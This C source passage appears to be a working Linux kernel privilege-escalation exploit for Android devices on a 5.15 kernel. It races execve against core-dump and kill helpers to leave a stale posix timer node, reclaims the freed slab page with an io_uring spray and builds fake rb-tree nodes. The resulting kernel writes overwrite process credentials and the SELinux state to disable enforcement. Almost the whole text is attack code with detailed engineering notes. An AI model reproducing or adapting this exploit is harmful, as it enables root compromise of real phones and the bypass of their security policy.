static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    /* The coredump walks these 50 000 VMAs, which keeps mm->core_state set
     * long enough for exec_mmap() to fail, but it must not write their
     * 200 MB: that page-cache flood takes the freshly discarded slab page
     * before the reclaim spray can.  DONTDUMP keeps the walk, drops the
     * payload. */
    {
        long mr = syscall(SYS_madvise, base, len, MADV_DONTDUMP);

        if (mr)
            logf("[!] DONTDUMP failed: %s\n", strerror(errno));
    }
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)atomic_fetch_add(&g_locker_cpu, 1);
    (void)x;

    pin(slot ? 3 : 1);
    while (!atomic_load(&g_go))
        sched_yield();
    atomic_fetch_add(&g_locker_started, 1);
    /* Keep contending the mmap write lock until the process group is
     * killed.  Stopping on the killer's signal would release the lock just
     * before the exec thread reaches mmap_read_lock_killable(), whose fast
     * path ignores a pending SIGKILL. */
    for (;;)
    {
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        atomic_fetch_add(&g_mprotect_count, 1);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}
/*
 * On 5.15 exec_mmap() takes signal->exec_update_lock with
 * down_write_killable(); the mmap read lock it takes for old_mm is
 * TASK_UNINTERRUPTIBLE.  So SIGKILL plus mprotect contention alone never
 * fails the exec: it just waits out the writer and completes.
 *
 * What does fail it is the explicit old_mm->core_state check: when a core
 * dump is in progress on the shared mm, exec_mmap() releases the lock and
 * returns -EINTR.  A CLONE_VM helper (separate process, same mm) that dies
 * from SIGSEGV starts that dump; RLIMIT_CORE must be non-zero or do_coredump
 * bails before installing core_state.
 */
static int crasher_fn(void *x)
{
    int cpu = (int)(long)x;
    int me = (int)syscall(SYS_getpid);
    int self = (int)syscall(SYS_gettid);
    char path[64];
    int fd;

    pin(cpu);
    /* bionic's getpid() keeps returning the parent's cached pid inside a raw
     * clone() child, so the tgid must come from the syscall: tgkill with the
     * cached value fails with EINVAL and the crasher never dumps. */
    fd = open("/data/local/tmp/98260_crash",
              O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0)
    {
        char b[48];
        int n = snprintf(b, sizeof(b), "%d %d\n", me, self);

        if (n > 0)
            (void)!write(fd, b, (size_t)n);
        close(fd);
    }
    /*
     * de_thread() waits with TASK_KILLABLE for the other threads and the old
     * leader; a fatal signal there returns -EAGAIN *before* the TID exchange,
     * which would let exit_itimers() dequeue the timer normally (no UAF).
     * The exchange and release_task(leader) inside de_thread() make
     * /proc/<exec tid> disappear.  Crash only after that: the zap SIGKILL
     * then arrives when the exec thread is already past the killable waits,
     * and mm->core_state makes exec_mmap() fail.
     */
    {
        int etid = 0;

        while (!(etid = atomic_load(&g_exec_tid)))
            sched_yield();
        snprintf(path, sizeof(path), "/proc/%d", etid);
    }
    while (access(path, F_OK) == 0)
        sched_yield();
    syscall(SYS_tgkill, me, self, SIGSEGV);
    for (;;)
        sched_yield();
}

static int killer_fn(void *x)
{
    int cpu = (int)(long)x;
    int tid, tgid;

    pin(cpu);
    while (!(tid = atomic_load(&g_exec_tid)))
        sched_yield();
    tgid = atomic_load(&g_target_tgid);
    for (;;)
    {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    _exit(0);
}
static int spawn_vm_helper_flags(int (*fn)(void *), void *arg, int flags)
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, flags, arg);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static int spawn_vm_helper(int (*fn)(void *), void *arg)
{
    return spawn_vm_helper_flags(fn, arg, CLONE_VM | SIGCHLD);
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)"", NULL};
    char *const envp[] = {NULL};
    (void)x;
    pin(g_cpu);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
        _exit(117);
    if (read(g_ack_r, &ack, 1) != 1)
        _exit(118);

    for (int i = 0; i < g_nfill; i++)
    {
        timer_t t;

        if (timer_create(CLOCK_MONOTONIC, &ev_none, &t))
            _exit(120);
    }
    for (int i = 0; i < g_pads; i++)
    {
        timer_t t;

        if (timer_create(CLOCK_MONOTONIC, &ev_none, &t))
            _exit(120);
    }
    {
        timer_t t;

        if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev_victim, &t))
            _exit(120);
        if (timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    for (int i = 0; i < g_post; i++)
    {
        timer_t t;

        if (timer_create(CLOCK_MONOTONIC, &ev_none, &t))
            _exit(120);
    }
    for (int i = 0; i < g_tail; i++)
    {
        timer_t t;

        if (timer_create(CLOCK_MONOTONIC, &ev_none, &t))
            _exit(120);
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
            _exit(122);
    }
    /* Keep the target paused until the parent has captured V and armed the
     * spray; the free still has not happened at this point. */
    if (g_timer_go_r >= 0)
    {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1)
            _exit(124);
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS)
        sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    /* Diagnostic: how many mprotect iterations did the lockers complete
     * before the exec?  A handful means each call really holds the mmap
     * write lock long enough to make exec_mmap() block. */
    {
        int fd = open("/data/local/tmp/98260_lockcnt",
                      O_WRONLY | O_CREAT | O_TRUNC, 0666);

        if (fd >= 0)
        {
            char b[64];
            int n = snprintf(b, sizeof(b), "%d\n",
                             atomic_load(&g_mprotect_count));

            if (n > 0)
                (void)!write(fd, b, (size_t)n);
            close(fd);
        }
    }
    /* The crasher polls /proc/<our old tid>: de_thread()'s exchange and
     * release_task(leader) make it vanish, and the crash/zap lands after
     * the killable waits, right before exec_mmap()'s core_state check. */
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&g_target_tgid, (int)syscall(SYS_getpid));
    pin(g_cpu);
    if (prepare_fragmented_range())
        _exit(110);
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn, NULL) < 0)
            _exit(111);
    /*
     * One killer per CPU except the exec CPU.  A single killer sharing the
     * exec thread's CPU only runs after that thread blocks, which loses the
     * race whenever the contended mmap_lock is free at exec_mmap(): the
     * exec then completes and the node is dequeued normally (comm=exe).
     * Killers on the other CPUs observe release_task(leader)'s ESRCH within
     * microseconds and make SIGKILL pending before the killable lock check.
     */
    for (int c = 0; c < 8; c++)
        if (c != g_cpu && spawn_vm_helper(killer_fn, (void *)(long)c) < 0)
            _exit(112);
    {
        struct rlimit rc = {RLIM_INFINITY, RLIM_INFINITY};

        (void)setrlimit(RLIMIT_CORE, &rc);
        if (spawn_vm_helper(crasher_fn, (void *)(long)g_cpu) < 0)
            _exit(113);
    }
    /*
     * A pthread shares files_struct, so begin_new_exec()'s unshare_files()
     * must duplicate the descriptor table after de_thread().  Tens of
     * thousands of fds turn that into a long enough window for the crasher
     * to install mm->core_state before exec_mmap() checks it (and under
     * memory pressure dup_fd() itself can fail with -ENOMEM).
     */
    for (int i = 0; i < 20000; i++)
        if (open("/dev/null", O_RDONLY) < 0)
            break;
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;)
        sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = {.tv_nsec = 200000};
    for (int i = 0; i < 50000; i++)
    {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void park_forever(const char *why)
{
    logf("[!] %s -- parking without reap (held=%d)\n", why, g_held);
    fflush(stdout);
    for (;;)
        pause();
}

/*
 * Stale timer node layout inside the reclaimed order-1 page.
 *   zero: parent=0 -> rb_erase writes 0 to target.
 *   fake: parent=node -> rb_erase writes node to target (task->cred); the
 *         fake cred fields are overlaid at the same offset by run_plant.
 */
static void build_payload(unsigned char *buf, size_t off,
                          unsigned long long parent, unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

/*
 * W1 fake subtree for the timerqueue cleanup loop.
 *
 * rb_erase(A) writes pc (our 64-bit pointer P) at selinux_state, but
 * cleanup_timerqueue() then erases the target again: rb_first() walks
 * S->rb_left (status_page, zero here) and returns S, whose parent is P.
 * A non-NULL parent would write into P and leave root->rb_node = S, so the
 * loop would spin forever.  The four nodes below make that second erase
 * take the mirror Case 1 rotation: root becomes W, and the next leftmost
 * node Z has parent_color 0, so erasing Z clears root->rb_node and the
 * loop terminates.
 *
 *   P (0x00): black, rb_left=W, rb_right=0
 *   W (0x40): red,   rb_left=Z, rb_right=V
 *   V (0x80): black leaf
 *   Z (0xc0): black leaf
 *
 * Result at selinux_state: P's bytes -> enforcing=0 (byte0), checkreqprot=0
 * (byte1), initialized=(P>>16)&0xff != 0, policycap[0..4]=high bytes.
 */
static void build_w1_tree(unsigned char *buf, unsigned long long p,
                          unsigned long long a)
{
    unsigned long long w = p + 0x40;
    unsigned long long v = p + 0x80;
    unsigned long long z = p + 0xc0;

    /* struct rb_node: __rb_parent_color +0x0, rb_right +0x8, rb_left +0x10.
     *
     * P: black, rb_right = A so rb_next(A) climbs A -> P -> NULL and the
     *    cached leftmost becomes NULL; rb_left = W is the red sibling the
     *    mirror Case 1 rotation consumes.
     * W: red, rb_right = V, rb_left = Z.
     * V, Z: black leaves. */
    *(unsigned long long *)(buf + 0x00) = 0;
    *(unsigned long long *)(buf + 0x08) = a;    /* rb_right */
    *(unsigned long long *)(buf + 0x10) = w;    /* rb_left  */
    *(unsigned long long *)(buf + 0x40) = 1;
    *(unsigned long long *)(buf + 0x48) = v;    /* rb_right */
    *(unsigned long long *)(buf + 0x50) = z;    /* rb_left  */
}

/* Target whose address depends on the KASLR slide computed inside
 * run_plant (selinux_state, __tracepoint_sys_exit).  NULL means `target` is
 * already absolute. */
struct plant_rel
{
    unsigned long long base;
    unsigned long long off;
};

enum stage_result
{
    STAGE_OK = 0,
    STAGE_RETRY = 1,
    STAGE_FAILED = 2,
};

struct plant_res
{
    int ok;
    int retry;
    unsigned long long w; /* mode 4/5: pointer value actually written */
};

static void run_plant(unsigned long long target, const struct plant_rel *rel,
                      int mode, struct plant_res *res, unsigned char *raw);

static enum stage_result stage_write_retry(unsigned long long target,
                                           const struct plant_rel *rel,
                                           int mode, const char *what,
                                           unsigned char *raw,
                                           int max_attempts,
                                           struct plant_res *out)
{
    struct plant_res r;
    enum stage_result ret = STAGE_RETRY;

    for (int attempt = 1; attempt <= max_attempts; attempt++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s attempt=%d/%d\n", what, attempt, max_attempts);
        run_plant(target, rel, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return STAGE_OK;
        }
        if (!r.retry)
            ret = STAGE_FAILED;
        logf("[-] stage %s miss; retrying\n", what);
    }
    return ret;
}

static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc is only a hit if one of our own allocations performed it.
 * A system allocation can take the freed page first; reaping that node
 * would treat the system page contents as an rb_node and panic.
 *
 * posix_timers_cache uses order-1 slabs (31 x 264 bytes in two pages), and
 * discarded slabs go back to the buddy order-1 list.  The io_uring rings
 * and SQE arrays are __get_free_pages(1) blocks that we mmap and fill with
 * the full 8 KB slab image, so the only safe, layout-exact hit is
 *   page_alloc(order=1, pfn=slab_pfn) by the io_uring spraying thread.
 * Order-0/3 records are ignored: their content does not carry the image at
 * the slab-relative offsets.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long node_pfn,
                                unsigned long long slab_pfn)
{
    if (n < 24)
        return 0;
    for (size_t off = 16; off <= n - 8; off += 4)
    {
        size_t i = n - off;
        unsigned long long apfn;
        unsigned order;
        int pid, ours;

        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        apfn = u64(b, i);
        order = u32(b, i + 8);
        if (order > 10)
            continue;
        if (node_pfn < apfn || node_pfn >= apfn + (1ULL << order))
            continue;
        /*
         * The newest covering record decides who owns the page.  Returning
         * +1 just because *some* older record was ours is what produced a
         * false hit: a foreign order-1 allocation held the block, the reap
         * then walked that task's pages and panicked.
         */
        pid = (int)u32(b, i - 4);
        ours = pid == g_ur_tid || pid == atomic_load(&g_main_tid);
        for (int j = 0; !ours && j < 8; j++)
            if (pid == atomic_load(&g_ps_tid[j]))
                ours = 1;
        if (!ours)
            return -1;
        /*
         * We only fill our own 8 KB-or-larger blocks with the tiled slab
         * image, and only a block that starts at or below the slab and
         * covers both of its pages carries that image at the slab-relative
         * offsets.  An order-0 record (or a block that starts past the
         * slab) cannot be the allocation whose contents we control, so
         * veto it instead of reaping with a payload that is not ours.
         */
        if (order < 1 || apfn > slab_pfn ||
            apfn + (1ULL << order) < slab_pfn + 2)
            return -1;
        return 1;
    }
    return 0;
}

/* Diagnostic: the first page_alloc of any task whose block covers the
 * victim pfn.  Tells us whether the freed block was taken by the system
 * (and at which order) or is still sitting free. */
static int scan_page_alloc_any(const unsigned char *b, size_t n,
                               unsigned long long pfn, unsigned *order_out,
                               int *pid_out, unsigned long long *apfn_out)
{
    if (n < 24)
        return 0;
    for (size_t off = 16; off <= n - 8; off += 4)
    {
        size_t i = n - off;
        unsigned long long apfn;
        unsigned order;

        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        apfn = u64(b, i);
        order = u32(b, i + 8);
        if (order > 10)
            continue;
        if (pfn < apfn || pfn >= apfn + (1ULL << order))
            continue;
        *order_out = order;
        *pid_out = (int)u32(b, i - 4);
        *apfn_out = apfn;
        return 1;
    }
    return 0;
}

/* During the reclaim window only two CPUs allocate: the burst worker pinned
 * to the CPU that discarded the slab, and the main thread pinned to g_cpu.
 * Reading the other six rings costs seconds of memcpy per pass and adds
 * nothing (measured: a full 8-ring pass after the ladder alone took 3.8 s,
 * which is long enough for the window to close). */
static int hit_ring(int cpu, unsigned char *raw, size_t cap,
                    unsigned long long node_pfn, unsigned long long slab_pfn)
{
    long m = read_fd(g_rawfd[cpu], raw, cap);

    return m > 0 ? scan_page_alloc_ours(raw, (size_t)m, node_pfn, slab_pfn) : 0;
}

/* A hit is only accepted when our own allocation is the newest record that
 * covers the node page and no scanned ring shows a later foreign owner.
 * Cross-ring ordering is unknowable without timestamps, so any foreign
 * covering record poisons the whole window. */
static int g_own_seen, g_foreign_seen;

static void offer_ring(int cpu, unsigned char *raw, size_t cap,
                       unsigned long long node_pfn,
                       unsigned long long slab_pfn)
{
    int ow = hit_ring(cpu, raw, cap, node_pfn, slab_pfn);

    if (ow > 0)
        g_own_seen = 1;
    else if (ow < 0)
        g_foreign_seen = 1;
}

/*
 * Second opinion before a reap.  The per-CPU rings carry no global order,
 * so a foreign allocation that took the page right after one of our blocks
 * can still be sitting unread in another ring while the first pass already
 * sees "ours".  Reaping on that state hands rb_erase() a page we do not
 * control, which is the panic this whole predicate exists to avoid.
 */
static int confirm_own(unsigned char *raw, unsigned long long node_pfn,
                       unsigned long long slab_pfn)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 &&
            scan_page_alloc_ours(raw, (size_t)m, node_pfn, slab_pfn) < 0)
            return 0;
    }
    return 1;
}

/* T and its VM helpers live in a private process group. PDEATHSIG is wrong
 * here: the creating thread can die during execve while the helpers must keep
 * racing. The controller cleans the whole group only after T reaches a terminal
 * plant state. */
static void kill_target_group(pid_t target)
{
    if (target > 0)
        (void)!kill(-target, SIGKILL);
}

/*
 * After de_thread() the pid we wait on is the exec'ing thread B, which called
 * prctl(PR_SET_NAME, "yexec").  A failed execve (killed in exec_mmap) leaves
 * that name in place; a completed execve rewrites comm with the new image.
 * Only the failed case leaves the stale timerqueue node behind.
 */
static int target_exec_done(pid_t pid, char *out, size_t cap)
{
    char path[64];
    char buf[64] = {0};
    int fd, n;

    if (out && cap)
        out[0] = 0;
    snprintf(path, sizeof(path), "/proc/%d/comm", (int)pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    for (int i = 0; i < n; i++)
        if (buf[i] == '\n')
            buf[i] = 0;
    if (out && cap)
        snprintf(out, cap, "%s", buf);
    return strcmp(buf, "yexec") != 0;
}

/*
 * io_uring order-1 page spray.
 *
 * posix_timers_cache allocates 31 objects of 264 bytes in two pages, i.e.
 * order-1 slabs (slabinfo: "264 31 2").  discard_slab() frees the block to
 * the buddy order-1 list, so an order-1 allocation is the only allocation
 * that maps back onto the *same* two pages with a layout-preserving offset.
 *
 * io_uring_setup(128) allocates both ctx->rings and ctx->sq_sqes with
 * __get_free_pages(): ring = ALIGN(4928, 4096) + ALIGN(4416, 4096) = 8192,
 * sqes = 128 * 64 = 8192, so both are exactly one order-1 block.  The
 * mmap size check in io_uring_mmap() rejects anything larger than the head
 * page's compound size, which confirms the order empirically.  We never
 * submit SQEs, so overwriting the ring with the 8 KB slab image is inert.
 */
#define UR_ENTRIES 128
#define UR_BLOCK 8192
#define UR_MAX_INST 16384
static int *g_ur_fd;
static void **g_ur_sq;
static void **g_ur_qe;
static int *g_ur_sz;
static int g_ur_cap;
static _Atomic int g_ur_n;
static int g_ur_budget = UR_MAX_INST;
static int g_ur_max = 4096;

/* block size = compound size of ctx->rings / ctx->sq_sqes for that entry
 * count, measured with the io_uring_mmap() size check on this device. */
static int ur_block_for(int entries)
{
    if (entries >= 65536)
        return 4 << 20;
    if (entries >= 32768)
        return 2 << 20;
    if (entries >= 16384)
        return 1 << 20;
    if (entries >= 8192)
        return 512 << 10;
    if (entries >= 4096)
        return 256 << 10;
    if (entries >= 2048)
        return 128 << 10;
    if (entries >= 768)
        return 64 << 10;
    if (entries >= 384)
        return 32 << 10;
    if (entries >= 192)
        return 16 << 10;
    if (entries >= 96)
        return 8 << 10;
    return 4 << 10;
}

static void ur_release(void)
{
    int n = (int)g_ur_n;

    for (int i = 0; i < n; i++)
    {
        if (g_ur_sq[i])
            munmap(g_ur_sq[i], g_ur_sz[i]);
        if (g_ur_qe[i])
            munmap(g_ur_qe[i], g_ur_sz[i]);
        if (g_ur_fd[i] >= 0)
            close(g_ur_fd[i]);
    }
    g_ur_n = 0;
}

/* io_uring blocks are aligned to their compound order (>= 8 KB) and the
 * victim slab is 8 KB aligned inside one, so the slab image placed at every
 * 8 KB boundary of the block lands at the right slab-relative offset. */
static void ur_fill(void *m, int block, const unsigned char *pat8k)
{
    for (int off = 0; off < block; off += 8192)
        memcpy((char *)m + off, pat8k, 8192);
}

static int ur_spray_locked(const unsigned char *pat8k, int entries, int maxn)
{
    struct io_uring_params p;
    int block = ur_block_for(entries);
    int base = (int)g_ur_n;

    if (!g_ur_fd)
    {
        g_ur_cap = UR_MAX_INST;
        g_ur_fd = calloc((size_t)g_ur_cap, sizeof(*g_ur_fd));
        g_ur_sq = calloc((size_t)g_ur_cap, sizeof(*g_ur_sq));
        g_ur_qe = calloc((size_t)g_ur_cap, sizeof(*g_ur_qe));
        g_ur_sz = calloc((size_t)g_ur_cap, sizeof(*g_ur_sz));
        if (!g_ur_fd || !g_ur_sq || !g_ur_qe || !g_ur_sz)
            return 0;
    }
    if (maxn <= 0)
        return 0;
    g_ur_tid = (int)syscall(SYS_gettid);
    for (int i = 0; i < maxn; i++)
    {
        /* Reserve a slot first: the array writes are per-slot, so the eight
         * CPU threads can run io_uring_setup() concurrently instead of
         * serialising on a mutex.  A serialised stream leaves hundreds of
         * microseconds between order-1 requests, which is enough for a
         * system order-0 allocation to split the freed slab block. */
        int slot = atomic_fetch_add(&g_ur_n, 1);
        int fd;
        void *sq, *qe;

        if (slot >= g_ur_budget)
        {
            atomic_fetch_sub(&g_ur_n, 1);
            break;
        }
        memset(&p, 0, sizeof(p));
        fd = (int)syscall(SYS_io_uring_setup, entries, &p);
        if (fd < 0 && errno == ENOMEM && entries > 128)
        {
            logf("[ur] fallback 128 at %d entries=%d block=%d: %s\n",
                 i, entries, block, strerror(errno));
            entries = 128;
            block = 8192;
            memset(&p, 0, sizeof(p));
            fd = (int)syscall(SYS_io_uring_setup, entries, &p);
        }
        if (fd < 0)
        {
            atomic_fetch_sub(&g_ur_n, 1);
            logf("[ur] setup stop at %d entries=%d block=%d: %s "
                 "(memavail=%ldkB ur=%d budget=%d)\n",
                 i, entries, block, strerror(errno),
                 meminfo_kb("MemAvailable"), (int)g_ur_n, g_ur_budget);
            break;
        }
        sq = mmap(NULL, block, PROT_READ | PROT_WRITE, MAP_SHARED, fd,
                  IORING_OFF_SQ_RING);
        qe = mmap(NULL, block, PROT_READ | PROT_WRITE, MAP_SHARED, fd,
                  IORING_OFF_SQES);
        if (sq == MAP_FAILED || qe == MAP_FAILED)
        {
            if (sq != MAP_FAILED)
                munmap(sq, block);
            if (qe != MAP_FAILED)
                munmap(qe, block);
            close(fd);
            atomic_fetch_sub(&g_ur_n, 1);
            logf("[ur] mmap stop at %d entries=%d block=%d: %s "
                 "(memavail=%ldkB ur=%d budget=%d)\n",
                 i, entries, block, strerror(errno),
                 meminfo_kb("MemAvailable"), (int)g_ur_n, g_ur_budget);
            break;
        }
        g_ur_fd[slot] = fd;
        g_ur_sq[slot] = sq;
        g_ur_qe[slot] = qe;
        g_ur_sz[slot] = block;
        ur_fill(sq, block, pat8k);
        ur_fill(qe, block, pat8k);
    }
    return (int)g_ur_n - base;
}

static int ur_spray(const unsigned char *pat8k, int entries, int maxn)
{
    return ur_spray_locked(pat8k, entries, maxn);
}

/*
 * The freed slab block lands on the per-CPU page list of whichever CPU ran
 * the RCU callback (order <= 3 stays on PCP on 5.15).  Allocations issued
 * from the other CPUs never see it.  One spray thread per CPU keeps a
 * request in flight on every PCP, so the block is taken by its own CPU.
 */
struct ps_arg
{
    const unsigned char *pat8k;
    int cpu;
    int mode; /* 3 = parked order-1 io_uring bursts */
};

static void *ps_thread(void *x)
{
    struct ps_arg *a = x;

    atomic_store(&g_ps_tid[a->cpu], (int)syscall(SYS_gettid));
    pin(a->cpu);
    if (a->mode == 3)
    {
        /* Parked order-1 burst worker.  The freed slab pages go to the
         * order-1 PCP list of the CPU that ran the RCU callback; that CPU is
         * only known from the ring the mm_page_free record shows up in.
         * Each trigger drains a whole RCU batch (68 slabs) plus slack:
         * rmqueue_pcplist() pops the newest page first, so the victim is
         * reached as long as the burst outruns the system's own requests. */
        while (atomic_load(&g_ps_run))
        {
            if (!atomic_load(&g_cpu_burst[a->cpu]))
            {
                usleep(15);
                continue;
            }
            atomic_store(&g_cpu_burst[a->cpu], 0);
            for (int k = 0; k < 4; k++)
            {
                (void)ur_spray(a->pat8k, 128, 32);
                (void)ur_spray(a->pat8k, 256, 8);
                (void)ur_spray(a->pat8k, 512, 4);
            }
            atomic_store(&g_cpu_burst_done[a->cpu], 1);
        }
        return NULL;
    }
    while (atomic_load(&g_ps_run))
    {
        /* Bursts of four order-1 setups per thread: the freed block sits at
         * the order-1 list head, so a tight burst is what beats the system's
         * order-0 split requests.  The short sleep spreads the budget over
         * ~60 ms so the stream is still alive when the RCU callback discards
         * the slab (observed anywhere from +3 ms to +130 ms). */
        if (ur_spray(a->pat8k, 128, 4) <= 0)
            usleep(200);
        else
            usleep(80);
    }
    return NULL;
}

struct rd_arg
{
    int pid;
    int cpu;
};

/* Holds task->signal->exec_update_lock for read while unwinding the stack.
 * exec_mmap()'s down_write_killable() then fails its trylock and enters the
 * TASK_KILLABLE slow path, where the killers' SIGKILL (sent right after
 * de_thread()'s ESRCH) turns it into -EINTR.  That is the only failure
 * point after the TID exchange that is reachable on 5.15. */
static void *proc_reader(void *x)
{
    struct rd_arg *a = x;
    char path[64];
    char buf[4096];
    int fd;

    pin(a->cpu);
    snprintf(path, sizeof(path), "/proc/%d/stack", a->pid);
    while (atomic_load(&g_rd_run))
    {
        fd = open(path, O_RDONLY);
        if (fd < 0)
        {
            sched_yield();
            continue;
        }
        (void)!read(fd, buf, sizeof(buf));
        close(fd);
    }
    return NULL;
}

/*
 * One plant attempt:
 *
 *   1. fork the target and let it allocate NFILL + PADS timers;
 *   2. capture the victim k_itimer (the last one) from the kmem trace;
 *   3. build the fake timerqueue node / fake cred in an 8 KB pattern;
 *   4. release the target into execve() and wait for the zombie;
 *   5. spray order-1 io_uring blocks until the victim page is ours;
 *   6. reap the zombie -> cleanup_timerqueue() -> rb_erase() performs the
 *      requested write:
 *        mode 0 = zero, mode 2 = node/cred pointer,
 *        mode 4 = page pointer (selinux_state, odd byte2 required),
 *        mode 5 = page pointer | 3 (selinux_state+2 repair).
 *
 * Any miss keeps the zombie parked: reaping an uncontrolled stale node
 * panics this kernel.
 */
static void run_plant(unsigned long long target, const struct plant_rel *rel,
                      int mode, struct plant_res *res, unsigned char *raw)
{
    int tag = 1;
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0, node_pfn = 0;
    unsigned char *payload = NULL;
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    atomic_store(&g_main_tid, (int)syscall(SYS_gettid));
    /* The selwrite path enters a plant before main's ensure_raw(); without
     * this every trace fd stays -1 and the hit oracle is silently blind. */
    ensure_raw();
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    /* Pad the node partial list before the victim's allocations (X Fold6). */
    /* Vary the NFILL alignment per attempt so the victim slab is not always
     * the slab that ends up in the retained CPU-partial batch. */
    g_nfill = g_nfill_base + g_nfill_bias;
    /* NFILL fillers, then PADS, then the victim: the victim is the last
     * k_itimer allocated, so its slab is the last one exit_itimers() frees. */
    g_victim_idx = g_nfill + g_pads;
    g_plant_attempt++;
    pad2_reset();
    pad_partial();
    unlink("/data/local/tmp/98260_lockcnt");
    unlink("/data/local/tmp/98260_crash");
    unlink("/data/local/tmp/98260_exec_ran");
    unlink("/data/local/tmp/core");
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0)
    {
        if (setpgid(0, 0))
            _exit(116);
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    g_timer_go_w = timer_go[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        kill_target_group(T);
        return;
    }
    kmem_alloc_event(1);
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
